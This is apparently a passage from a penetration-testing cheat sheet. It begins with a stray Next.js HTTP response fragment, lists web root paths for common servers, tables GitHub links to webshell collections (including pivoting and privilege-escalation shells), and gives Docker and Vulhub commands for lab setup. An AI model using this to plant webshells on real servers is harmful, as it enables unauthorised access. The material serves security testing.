		x-action-redirect: /login?a=Windowserver2022\administrator;push
		content-type: text/x-component
		date: Sat, 21 Nov 2026 07:18:06 GMT
		Connection: keep-alive
		Keep-Alive: timeout=5
		Content-Length: 8147
		
		2:I["(app-pages-browser)/./node_modules/next/dist/next-devtools/userspace/app/segment-explorer-node.js",["app-pages-internals","static/chunks/app-pages-internals.js"],"SegmentViewNode"]

```
-----------------

### III. List of common paths for the DocumentRoot directory (Web root directory)
```
➤ XAMP/WAMP (Windows) = "c:\XAMPP\htdocs\" or "C:\wamp64\www\"
➤ IIS (Windows) = "C:\inetpub\wwwroot\"
➤ Apache (Linux) = '/var/www' (configuration found in the file '/etc/httpd/conf/httpd.conf' or '/etc/apache2/sites-available/default')
➤ Apache (Linux) = "/var/www/html/example.com/"
➤ Apache (Unix) = “/usr/local/Apache2.2/htdocs/”
➤ Apache (Windows) = "C:\Program Files\Apache Software Foundation\Apache2.2\htdocs\"
➤ Apache Tomcat (Windows) = "C:\Program Files\Apache Software Foundation\Tomcat 11.0\webapps\" or "C:\Tomcat11\webapps\"
➤ Apache Tomcat (Linux) = "/var/lib/tomcat11/webapps/" or "/opt/tomcat/webapps/" or "/usr/local/tomcat/webapps/"
➤ NGINX (Linux) = '/data/www/' or '/data/w3/' or '/var/www/html/' or '/usr/share/nginx/html/' or "/usr/local/nginx/html/' (config files can be found in the directory: '/usr/local/nginx/conf' or /etc/nginx' or '/usr/local/etc/nginx')
➤ NGINX (Windows) = "C:\nginx\html\"
➤ WebSphere (Windows) = "C:\program files\ibm http server\htdocs\" or "C:\WebSphere\IHS\"
➤ WebSphere (Linux) = "/opt/IBM/WebSphere/AppServer/profiles/AppSrv01/installedApps/" or "/opt/IBM/HTTPServer/htdocs/" (IBM HTTP Server document root)
➤ WebLogic (Windows) = "C:\Oracle\Middleware\user_projects\domains\base_domain\autodeploy\" or "C:\Oracle\Middleware\user_projects\domains\base_domain\"
➤ WebLogic (Linux) = "/u01/app/oracle/middleware/user_projects/domains/base_domain/autodeploy/" or "/u01/app/oracle/middleware/user_projects/domains/base_domain/servers/ManagedServer1/tmp/_WL_user/" or "/opt/weblogic/applications/"
➤ ...
```

-----------------

### IV. Usefull Github links for Webshells

| Webshell | URL |
| :-----: | :-----: |
| All types | https://github.com/tennc/webshell |
| All types | https://github.com/xl7dev/WebShell | 	
| All types | https://github.com/BlackArch/webshells/tree/master |
| All types | https://github.com/alphaSeclab/awesome-webshell/ |
| .NET (ASPX) | https://github.com/tennc/webshell/tree/master/aspx/asp.net-backdoors |
| .NET (ASPX) | https://github.com/antonioCoco/SharPyShell |
| .NET (ASP) | https://github.com/tennc/webshell/tree/master/fuzzdb-webshell/asp |
| JAVA | https://github.com/SecurityRiskAdvisors/cmd.jsp |
| JAVA | https://github.com/tennc/webshell/tree/master/fuzzdb-webshell/jsp |
| PHP | https://github.com/WhiteWinterWolf/wwwolf-php-webshell |
| PHP | https://github.com/tennc/webshell/tree/master/fuzzdb-webshell/php |
| PHP | https://github.com/bayufedra/Tiny-PHP-Webshell |
| PHP | https://github.com/epinna/weevely3 |
| PHP | https://www.acunetix.com/blog/articles/web-shells-101-using-php-introduction-web-shells-part-2/ https://www.acunetix.com/blog/articles/keeping-web-shells-undercover-an-introduction-to-web-shells-part-3/ |
| Nodejs | https://github.com/Zibri/wshell3 |
| Multiple types | https://github.com/EatonChips/wsh |
| Multiple types | https://github.com/hosch3n/msmap |
| Webshell for pivoting (TCP tunnelling over HTTP) | https://github.com/blackarrowsec/pivotnacci |
| Webshell for pivoting (TCP tunnelling over HTTP) | https://github.com/L-codes/Neo-reGeorg |
| Webshell for pivoting (TCP tunnelling over HTTP) | https://github.com/SecarmaLabs/chunkyTuna |
| Webshell for privesc | https://github.com/blackarrowsec/redteam-research/tree/master/Hanshell |


-----------------

### V. Quickly set up a test environment using Docker
#### Docker can be used to quickly set up a testing environment (https://hub.docker.com/search?q=)
```
For examples:
➤ docker pull tomcat
➤ docker pull phpmyadmin
➤ docker pull nginx
➤ docker pull ismaleiva90/weblogic12
➤ docker pull jboss/keycloak
➤ docker pull wordpress
➤ ..
```
#### Projects like 'Vulhub' can also be very useful (https://github.com/vulhub/vulhub) 
```
➤ Jboss Web server - https://github.com/vulhub/vulhub/tree/master/jboss
➤ Tomcat Web server - https://github.com/vulhub/vulhub/tree/master/tomcat
➤ Weblogic Web server - https://github.com/vulhub/vulhub/tree/master/weblogic
➤ Nginx Web server - https://github.com/vulhub/vulhub/tree/master/nginx
➤ PhpMyAdmin portal - https://github.com/vulhub/vulhub/tree/master/phpmyadmin
➤ Jenkins server - https://github.com/vulhub/vulhub/tree/master/jenkins
➤ ...
```
